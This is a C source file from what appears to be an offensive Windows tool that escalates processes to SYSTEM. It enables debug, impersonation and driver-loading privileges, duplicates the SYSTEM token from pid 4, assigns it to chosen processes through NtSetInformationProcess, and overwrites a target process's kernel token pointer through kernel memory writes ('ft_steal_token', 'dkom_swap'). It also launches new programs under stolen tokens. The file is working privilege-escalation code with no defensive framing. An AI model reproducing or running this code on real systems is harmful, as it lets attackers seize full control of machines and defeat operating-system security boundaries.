#include "ft.h"

#include <string.h>

#define FT_PROCESS_ACCESS_TOKEN_CLASS 9

typedef LONG (WINAPI *ft_nt_set_info_fn)(HANDLE, ULONG, PVOID, ULONG);

typedef struct ft_process_access_token {
    HANDLE Token;
    HANDLE Thread;
} ft_process_access_token;

static int ft_token_id_of_handle(HANDLE proc, uint64_t* token_id) {
    HANDLE tok = NULL;
    TOKEN_STATISTICS ts;
    DWORD sz = 0;
    int ok = 0;

    if (!proc || !token_id) return 0;
    *token_id = 0;
    if (!OpenProcessToken(proc, TOKEN_QUERY, &tok)) return 0;
    if (GetTokenInformation(tok, TokenStatistics, &ts, sizeof ts, &sz)) {
        *token_id = ((uint64_t)(uint32_t)ts.TokenId.HighPart << 32) |
                    (uint32_t)ts.TokenId.LowPart;
        ok = 1;
    }
    CloseHandle(tok);
    return ok;
}

static int ft_system_token_luid(ft_ctx* c, uint64_t* luid) {
    uint64_t sys_tok = 0;
    uint64_t id = 0;

    if (!c || !luid) return 0;
    if (c->sys_token == 0) {
        if (ft_km_read64(c, c->sys_ep + c->ep_token_off, &sys_tok) != FTR_VAL ||
            !ft_is_kernel_ptr(sys_tok)) {
            return 0;
        }
        c->sys_token = sys_tok;
    }
    if (ft_km_read64(c, (c->sys_token & ~0xFULL) + c->ep_luid_delta, &id) != FTR_VAL) {
        return 0;
    }
    if (id == 0) return 0;
    *luid = id;
    return 1;
}

static int ft_enable_privilege(const char* name) {
    TOKEN_PRIVILEGES tp;
    HANDLE tok = NULL;
    BOOL ok;

    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
                         TRUE, &tok)) {
        if (!OpenProcessToken(GetCurrentProcess(),
                              TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok)) {
            return 0;
        }
    }
    memset(&tp, 0, sizeof tp);
    tp.PrivilegeCount = 1;
    if (!LookupPrivilegeValueA(NULL, name, &tp.Privileges[0].Luid)) {
        CloseHandle(tok);
        return 0;
    }
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    SetLastError(ERROR_SUCCESS);
    ok = AdjustTokenPrivileges(tok, FALSE, &tp, 0, NULL, NULL);
    CloseHandle(tok);
    return (ok && GetLastError() != ERROR_NOT_ALL_ASSIGNED) ? 1 : 0;
}

int ft_enable_all_privileges(ft_ctx* c) {
    int n = 0;
    (void)c;
    if (ft_enable_privilege("SeDebugPrivilege")) n++;
    if (ft_enable_privilege("SeImpersonatePrivilege")) n++;
    if (ft_enable_privilege("SeAssignPrimaryTokenPrivilege")) n++;
    if (ft_enable_privilege("SeIncreaseQuotaPrivilege")) n++;
    if (ft_enable_privilege("SeTakeOwnershipPrivilege")) n++;
    if (ft_enable_privilege("SeBackupPrivilege")) n++;
    if (ft_enable_privilege("SeRestorePrivilege")) n++;
    if (ft_enable_privilege("SeLoadDriverPrivilege")) n++;
    return n;
}

static HANDLE ft_duplicate_token_for_pid(uint32_t pid, int primary) {
    HANDLE proc = NULL;
    HANDLE tok = NULL;
    HANDLE dup = NULL;
    TOKEN_TYPE type = primary ? TokenPrimary : TokenImpersonation;

    if (!pid) return NULL;
    proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!proc) proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!proc) return NULL;
    if (!OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY, &tok)) {
        CloseHandle(proc);
        return NULL;
    }
    CloseHandle(proc);
    if (!DuplicateTokenEx(tok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation,
                          type, &dup)) {
        dup = NULL;
        if (!DuplicateTokenEx(tok, MAXIMUM_ALLOWED, NULL, SecurityImpersonation,
                              type, &dup)) {
            CloseHandle(tok);
            return NULL;
        }
    }
    CloseHandle(tok);
    return dup;
}

static LONG ft_assign_process_token(HANDLE process, HANDLE token) {
    HMODULE ntdll;
    union { FARPROC p; ft_nt_set_info_fn f; } u;
    ft_process_access_token pat;

    if (!process || !token) return -1;
    ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return -1;
    u.p = GetProcAddress(ntdll, "NtSetInformationProcess");
    if (!u.p) return -1;
    memset(&pat, 0, sizeof pat);
    pat.Token = token;
    pat.Thread = NULL;
    return u.f(process, FT_PROCESS_ACCESS_TOKEN_CLASS, &pat, (ULONG)sizeof pat);
}

void ft_revert_impersonation(ft_ctx* c) {
    if (!c || !c->impersonating) return;
    SetThreadToken(NULL, NULL);
    if (c->imp_token) {
        CloseHandle(c->imp_token);
        c->imp_token = NULL;
    }
    c->impersonating = 0;
}

int ft_impersonate_system(ft_ctx* c) {
    HANDLE dup = NULL;

    if (!c) return 0;
    if (ft_proc_is_system(c)) return 1;
    ft_enable_all_privileges(c);
    dup = ft_duplicate_token_for_pid(4, 0);
    if (!dup) {
        ft_err(c, "impersonate_system_token", "\"err\":%lu", GetLastError());
        return 0;
    }
    if (!SetThreadToken(NULL, dup)) {
        ft_err(c, "impersonate_system_set", "\"err\":%lu", GetLastError());
        CloseHandle(dup);
        return 0;
    }
    if (c->imp_token) CloseHandle(c->imp_token);
    c->imp_token = dup;
    c->impersonating = 1;
    ft_enable_all_privileges(c);
    return 1;
}

int ft_elevate_self(ft_ctx* c) {
    uint32_t self_pid = ft_proc_self_pid();
    ft_sb f;

    if (!c) return FT_E_INTERNAL;
    if (ft_proc_is_system(c)) {
        ft_ok(c, "elev_self_already_system", "\"pid\":%u", self_pid);
        return FT_OK;
    }
    if (!ft_impersonate_system(c)) return FT_E_PRIV;
    ft_sb_init(&f);
    ft_sb_addf(&f, "\"pid\":%u,\"mode\":\"impersonation\"", self_pid);
    ft_ok(c, "elev_self", f.buf);
    ft_sb_free(&f);
    return FT_OK;
}

static void ft_hold_system_token_reference(ft_ctx* c) {
    HANDLE proc = NULL;
    HANDLE tok = NULL;
    HANDLE remote = NULL;

    if (!c) return;
    proc = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION, FALSE, 4);
    if (!proc) return;
    if (!OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY, &tok)) {
        CloseHandle(proc);
        return;
    }
    if (DuplicateHandle(GetCurrentProcess(), tok, proc, &remote, 0, FALSE,
                        DUPLICATE_SAME_ACCESS)) {
        ft_info(c, "token_ref_held", "\"pid\":4");
    } else {
        ft_warn(c, "token_ref_failed", "\"err\":%lu", GetLastError());
    }
    (void)remote;
    CloseHandle(tok);
    CloseHandle(proc);
}

static int ft_steal_token(ft_ctx* c, uint64_t target_ep, uint64_t* orig_out,
                          uint64_t* new_out) {
    uint64_t sys_tok = 0;
    uint64_t tgt_tok = 0;
    uint64_t verify = 0;

    if (ft_km_read64(c, c->sys_ep + c->ep_token_off, &sys_tok) != FTR_VAL ||
        !ft_is_kernel_ptr(sys_tok)) {
        ft_err(c, "elev_no_sys_token", "\"sys_ep\":\"0x%llx\"",
               (unsigned long long)c->sys_ep);
        return FT_E_VALIDATE;
    }
    c->sys_token = sys_tok;

    if (ft_km_read64(c, target_ep + c->ep_token_off, &tgt_tok) != FTR_VAL ||
        !ft_is_kernel_ptr(tgt_tok)) {
        ft_err(c, "elev_no_target_token", "\"eproc\":\"0x%llx\"",
               (unsigned long long)target_ep);
        return FT_E_VALIDATE;
    }
    if (orig_out) *orig_out = tgt_tok;
    if (new_out) *new_out = sys_tok;

    if (c->dry_run) {
        ft_ok(c, "elev_dryrun", "\"old\":\"0x%llx\",\"new\":\"0x%llx\"",
              (unsigned long long)tgt_tok, (unsigned long long)sys_tok);
        return FT_OK;
    }

    if (ft_km_write64(c, target_ep + c->ep_token_off, sys_tok) != 1) {
        ft_err(c, "elev_write_failed", "\"eproc\":\"0x%llx\"",
               (unsigned long long)target_ep);
        return FT_E_ACTION;
    }
    if (ft_km_read64(c, target_ep + c->ep_token_off, &verify) != FTR_VAL ||
        verify != sys_tok) {
        int rb = ft_km_write64(c, target_ep + c->ep_token_off, tgt_tok);
        ft_err(c, "elev_verify_failed", "\"rollback\":%d,\"readback\":\"0x%llx\"",
               rb ? 1 : 0, (unsigned long long)verify);
        return FT_E_VERIFY;
    }
    return FT_OK;
}

int ft_elevate_pid(ft_ctx* c, uint32_t pid) {
    uint64_t eproc = 0;
    uint64_t orig = 0, newtok = 0;
    uint64_t sys_luid = 0, got_luid = 0;
    int rc;
    ft_sb f;

    if (!c) return FT_E_INTERNAL;
    if (pid == 0) return FT_E_ARGS;
    ft_enable_all_privileges(c);
    if (!ft_proc_find_by_pid(c, pid, &eproc) || !eproc) {
        ft_err(c, "elev_pid_notfound", "\"pid\":%u", pid);
        return FT_E_TARGET;
    }
    if (!ft_system_token_luid(c, &sys_luid)) {
        ft_err(c, "elev_no_sys_luid", "");
        return FT_E_VALIDATE;
    }
    if (ft_token_id_of_process(c, pid, &got_luid) && got_luid == sys_luid) {
        ft_sb_init(&f);
        ft_sb_addf(&f, "\"pid\":%u,\"eproc\":\"0x%llx\",\"mode\":\"already_system\"",
                   pid, (unsigned long long)eproc);
        ft_ok(c, "elev_pid", f.buf);
        ft_sb_free(&f);
        return FT_OK;
    }
    if (!c->dry_run) {
        HANDLE dup = ft_duplicate_token_for_pid(4, 1);
        if (dup) {
            HANDLE proc = OpenProcess(PROCESS_SET_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION,
                                      FALSE, pid);
            if (proc) {
                LONG st = ft_assign_process_token(proc, dup);
                CloseHandle(proc);
                if (st >= 0) {
                    CloseHandle(dup);
                    dup = NULL;
                    if (ft_token_id_of_process(c, pid, &got_luid) &&
                        got_luid == sys_luid) {
                        ft_sb_init(&f);
                        ft_sb_addf(&f, "\"pid\":%u,\"eproc\":\"0x%llx\",\"mode\":\"process_access_token\"",
                                   pid, (unsigned long long)eproc);
                        ft_ok(c, "elev_pid", f.buf);
                        ft_sb_free(&f);
                        return FT_OK;
                    }
                    ft_warn(c, "elev_pid_token_verify", "\"pid\":%u", pid);
                } else {
                    ft_info(c, "elev_pid_fallback", "\"pid\":%u,\"status\":\"0x%08lx\"",
                            pid, (unsigned long)st);
                }
            }
            if (dup) CloseHandle(dup);
        }
    }
    if (!c->dry_run) ft_hold_system_token_reference(c);
    rc = ft_steal_token(c, eproc, &orig, &newtok);
    if (rc != FT_OK) return rc;
    if (c->dry_run) return FT_OK;
    if (!ft_token_id_of_process(c, pid, &got_luid)) {
        ft_warn(c, "elev_pid_no_token_query", "\"pid\":%u", pid);
    } else if (got_luid != sys_luid) {
        ft_err(c, "elev_pid_luid_mismatch",
               "\"pid\":%u,\"got\":\"0x%llx\",\"want\":\"0x%llx\"", pid,
               (unsigned long long)got_luid, (unsigned long long)sys_luid);
        (void)ft_km_write64(c, eproc + c->ep_token_off, orig);
        return FT_E_VERIFY;
    }
    ft_sb_init(&f);
    ft_sb_addf(&f, "\"pid\":%u,\"eproc\":\"0x%llx\",\"token\":\"0x%llx\",\"mode\":\"dkom_swap\"",
               pid, (unsigned long long)eproc, (unsigned long long)newtok);
    ft_ok(c, "elev_pid", f.buf);
    ft_sb_free(&f);
    return FT_OK;
}

static void ft_append_quoted(char* buf, size_t cap, size_t* len, const char* arg) {
    const char* p;
    size_t need;
    if (!arg) return;
    need = strlen(arg) * 2 + 8;
    if (*len + need >= cap) return;
    buf[(*len)++] = ' ';
    buf[(*len)++] = '"';
    for (p = arg; *p; p++) {
        if (*p == '\\') {
            size_t bs = 0;
            size_t i;
            while (p[bs] == '\\') bs++;
            if (p[bs] == '"') {
                for (i = 0; i < bs * 2; i++) buf[(*len)++] = '\\';
            } else if (p[bs] == '\0') {
                for (i = 0; i < bs * 2; i++) buf[(*len)++] = '\\';
            } else {
                for (i = 0; i < bs; i++) buf[(*len)++] = '\\';
            }
            p += bs - 1;
        } else if (*p == '"') {
            buf[(*len)++] = '\\';
            buf[(*len)++] = '"';
        } else {
            buf[(*len)++] = *p;
        }
    }
    buf[(*len)++] = '"';
    buf[*len] = '\0';
}

static int ft_build_cmdline(char* out, size_t cap, const char* exe,
                            char* const* argv) {
    size_t len = 0;
    int i;

    if (!out || cap < 8) return 0;
    if (!exe) return 0;
    out[0] = '\0';

    ft_append_quoted(out, cap, &len, exe);
    if (len > 0 && out[0] == ' ') {
        memmove(out, out + 1, len);
        len--;
        out[len] = '\0';
    }
    if (len > cap - 2) { len = cap - 2; out[len] = '\0'; }
    if (argv) {
        for (i = 0; argv[i] && i < FT_MAX_ARGS; i++) {
            ft_append_quoted(out, cap, &len, argv[i]);
        }
    }
    out[len] = '\0';
    return 1;
}

static int ft_start_token_process(ft_ctx* c, const char* exe, char* const* argv,
                                  int visible, HANDLE token, uint32_t* child_pid,
                                  HANDLE* process_out, HANDLE* thread_out) {
    char cmd[4096];
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    DWORD flags = (visible ? 0u : CREATE_NO_WINDOW) | CREATE_SUSPENDED;
    LONG st;

    if (!c || !exe || !*exe) return FT_E_ARGS;
    if (!ft_build_cmdline(cmd, sizeof cmd, exe, argv)) return FT_E_ARGS;
    if (c->dry_run) {
        ft_ok(c, "launch_dryrun", "\"cmd\":\"%s\"", cmd);
        return FT_OK;
    }
    if (!token) return FT_E_ARGS;
    memset(&si, 0, sizeof si);
    si.cb = (DWORD)sizeof si;
    memset(&pi, 0, sizeof pi);
    if (!CreateProcessA(exe, cmd, NULL, NULL, FALSE, flags, NULL, NULL, &si, &pi)) {
        ft_err(c, "launch_create_failed", "\"exe\":\"%s\",\"err\":%lu", exe,
               GetLastError());
        return FT_E_ACTION;
    }
    st = ft_assign_process_token(pi.hProcess, token);
    if (st < 0) {
        ft_err(c, "launch_assign_token", "\"pid\":%u,\"status\":\"0x%08lx\"",
               (unsigned)pi.dwProcessId, (unsigned long)st);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FT_E_PRIV;
    }
    if (ResumeThread(pi.hThread) == (DWORD)-1) {
        ft_err(c, "launch_resume", "\"pid\":%u,\"err\":%lu",
               (unsigned)pi.dwProcessId, GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FT_E_ACTION;
    }
    if (child_pid) *child_pid = (uint32_t)pi.dwProcessId;
    if (process_out) *process_out = pi.hProcess;
    else CloseHandle(pi.hProcess);
    if (thread_out) *thread_out = pi.hThread;
    else CloseHandle(pi.hThread);
    return FT_OK;
}

int ft_launch_system(ft_ctx* c, const char* exe, char* const* argv, int visible,
                     uint32_t* child_pid) {
    HANDLE tok = NULL;
    HANDLE proc = NULL;
    HANDLE thread = NULL;
    uint64_t sys_luid = 0, got_luid = 0;
    int rc;
    ft_sb f;

    if (!c || !exe || !*exe) return FT_E_ARGS;
    if (child_pid) *child_pid = 0;
    ft_enable_all_privileges(c);
    if (c->dry_run) return ft_start_token_process(c, exe, argv, visible, NULL, child_pid, NULL, NULL);
    tok = ft_duplicate_token_for_pid(4, 1);
    if (!tok) {
        ft_err(c, "launch_system_token", "\"err\":%lu", GetLastError());
        return FT_E_PRIV;
    }
    rc = ft_start_token_process(c, exe, argv, visible, tok, child_pid, &proc, &thread);
    CloseHandle(tok);
    if (rc != FT_OK) return rc;
    if (ft_token_id_of_process(c, 4, &sys_luid) &&
        ft_token_id_of_handle(proc, &got_luid) && got_luid != sys_luid) {
        ft_err(c, "launch_token_mismatch",
               "\"pid\":%u,\"child_luid\":\"0x%llx\",\"system_luid\":\"0x%llx\"",
               (unsigned)GetProcessId(proc), (unsigned long long)got_luid,
               (unsigned long long)sys_luid);
        TerminateProcess(proc, 1);
        CloseHandle(thread);
        CloseHandle(proc);
        return FT_E_VERIFY;
    }
    {
        DWORD code = 0;
        if (WaitForSingleObject(proc, 800) == WAIT_OBJECT_0 &&
            GetExitCodeProcess(proc, &code)) {
            ft_info(c, "launch_child_exit", "\"pid\":%u,\"code\":%lu",
                    (unsigned)GetProcessId(proc), (unsigned long)code);
        } else {
            ft_info(c, "launch_child_running", "\"pid\":%u",
                    (unsigned)GetProcessId(proc));
        }
    }
    ft_sb_init(&f);
    ft_sb_addf(&f, "\"pid\":%u,\"cmd\":", (unsigned)GetProcessId(proc));
    ft_sb_addj(&f, exe);
    ft_sb_addf(&f, ",\"system\":1,\"mode\":\"process_access_token\"");
    ft_ok(c, "launch", f.buf);
    ft_sb_free(&f);
    CloseHandle(thread);
    CloseHandle(proc);
    return FT_OK;
}

int ft_launch_as_pid(ft_ctx* c, uint32_t pid, const char* exe, char* const* argv,
                     int visible, uint32_t* child_pid) {
    HANDLE tok = NULL;
    HANDLE proc = NULL;
    HANDLE thread = NULL;
    uint64_t want_luid = 0, got_luid = 0;
    int rc;
    ft_sb f;

    if (!c || !exe || !*exe) return FT_E_ARGS;
    if (child_pid) *child_pid = 0;
    ft_enable_all_privileges(c);
    if (!ft_token_id_of_process(c, pid, &want_luid)) {
        ft_err(c, "launchas_no_token", "\"pid\":%u", pid);
        return FT_E_TARGET;
    }
    if (c->dry_run) {
        return ft_start_token_process(c, exe, argv, visible, NULL, child_pid, NULL, NULL);
    }
    tok = ft_duplicate_token_for_pid(pid, 1);
    if (!tok) {
        ft_err(c, "launchas_dup", "\"pid\":%u,\"err\":%lu", pid, GetLastError());
        return FT_E_PRIV;
    }
    rc = ft_start_token_process(c, exe, argv, visible, tok, child_pid, &proc, &thread);
    CloseHandle(tok);
    if (rc != FT_OK) return rc;
    if (ft_token_id_of_handle(proc, &got_luid) && got_luid != want_luid) {
        ft_err(c, "launchas_token_mismatch",
               "\"host_pid\":%u,\"pid\":%u,\"child_luid\":\"0x%llx\",\"want\":\"0x%llx\"",
               pid, (unsigned)GetProcessId(proc), (unsigned long long)got_luid,
               (unsigned long long)want_luid);
        TerminateProcess(proc, 1);
        CloseHandle(thread);
        CloseHandle(proc);
        return FT_E_VERIFY;
    }
    ft_sb_init(&f);
    ft_sb_addf(&f, "\"host_pid\":%u,\"pid\":%u,\"cmd\":", pid,
               (unsigned)GetProcessId(proc));
    ft_sb_addj(&f, exe);
    ft_sb_addf(&f, ",\"mode\":\"process_access_token\"");
    ft_ok(c, "launchas", f.buf);
    ft_sb_free(&f);
    CloseHandle(thread);
    CloseHandle(proc);
    return FT_OK;
}
